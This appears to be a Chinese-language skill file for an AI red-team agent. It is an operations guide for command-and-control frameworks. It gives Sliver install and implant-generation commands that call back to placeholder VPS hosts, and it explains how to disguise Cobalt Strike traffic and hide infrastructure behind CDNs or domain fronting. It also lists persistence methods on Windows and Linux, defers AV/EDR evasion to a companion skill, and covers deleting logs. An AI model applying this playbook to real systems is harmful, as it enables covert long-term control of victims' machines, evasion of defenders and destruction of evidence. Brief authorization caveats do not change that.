---
name: c2-framework
description: C2 框架运维：Sliver/CobaltStrike 团队服务器搭建、profile 伪装、会话管理与持久化分工
whenToUse: 需要长期控守多台目标、管理多个会话，或单次反弹 shell 不够用时
role: exploit
enabled: true
---

# C2 框架运维

`vps-reverse-shell` 解决「单个 shell」，本技能解决「多会话、可重连、能下发任务」。

**红线**：C2 只部署在**自有 VPS**，不要往目标机器装 listener。

## 选型

| 框架 | 优势 | 适用 |
| --- | --- | --- |
| **Sliver** | 开源、mTLS/HTTP/DNS 多协议、自带 SOCKS、无签名顾虑 | 首选，隐蔽性好 |
| **CobaltStrike** | 生态成熟（BOF、Aggressor）、团队协作好 | 有授权、团队作业 |
| **Havoc** | 开源、现代化 UI | CS 替代 |

## 一、Sliver 快速起步

```bash
# 服务端（VPS）
curl https://sliver.sh/install | sudo bash
sliver-server

# 生成 implant（按目标平台选）
generate --mtls <YOUR_VPS>:8888 --os windows --arch amd64 --save /tmp/
generate --http https://<YOUR_DOMAIN> --os linux --save /tmp/

# 起监听
mtls --lport 8888
https --lport 443 --domain <YOUR_DOMAIN>
```

### 会话管理
```
sessions            # 列会话
use <id>            # 进入会话
socks5 start        # 起 SOCKS5，接 chisel/suo5 技能做内网
interactive         # 交互式 shell
```

## 二、CobaltStrike profile 伪装

默认 profile 流量特征极明显，**必须改**：

1. sleep/beacon 间隔加 jitter（别用 60s 整数）
2. URI 改成业务合理路径（`/api/v2/status` 而非 `/beacon`）
3. User-Agent 用真实浏览器版本
4. 证书用合法域名签的（Let's Encrypt 也行）
5. 关闭 staging（`stage.stager` 关掉，减小特征）

参考 profile：`threatexpress/malleable-c2`、`rsmudge/Malleable-C2-Profiles`。

## 三、隐蔽性检查清单

| 项 | 判据 |
| --- | --- |
| 域名 | 有备案/有历史，不是新注册裸域名 |
| 证书 | 有效、CN 与域名一致 |
| 流量 | 能被正常 HTTPS 分析判为业务流量 |
| 出网 | 优先 443，避免非常规端口 |
| 重定向 | 前置 CDN/域前置，隐藏真实 IP |

## 四、持久化分工

**C2 会话 ≠ 持久化**。会话断了要靠持久化回来。

| 平台 | 手法 | 备注 |
| --- | --- | --- |
| Windows | 计划任务 / 服务 / 注册表 Run / WMI 订阅 | 计划任务最稳，服务权限最高 |
| Linux | crontab / systemd service / `.bashrc` / LD_PRELOAD | systemd 最隐蔽 |
| Web | 内存马 / webshell | 交给 `webshell-toolkit` |

**原则**：持久化要低频率、可自愈、能远程关闭。别写死每分钟回连的任务，EDR 一眼看穿。

## 五、操作纪律

1. **先测后打**：新 payload 先在测试机验证免杀（交给 `av-edr-bypass`）
2. **分级控守**：核心目标用低频 beacon，边缘目标可高频
3. **留退路**：至少两条独立回连通道（mTLS + HTTPS），一条被切还有另一条
4. **记录会话**：每个 session 调 `redteam_session_bind` 绑定到靶标，写明来源手法

## 六、收尾

演练结束按此顺序清理（**先确认已获授权**）：

1. 关闭持久化项（crontab / systemd / 计划任务）
2. 结束 implant 进程
3. 删上传文件与日志痕迹（交给痕迹清理技能）
4. 关闭 VPS 上的 listener 与重定向

## 记录要求

- 每个会话落地调 `redteam_session_bind`，记协议、域名、上线时间
- C2 基础设施（域名/IP/证书）单独记，**不要和靶标混在一起**
- 关闭时记一条，避免下次误判为仍在控守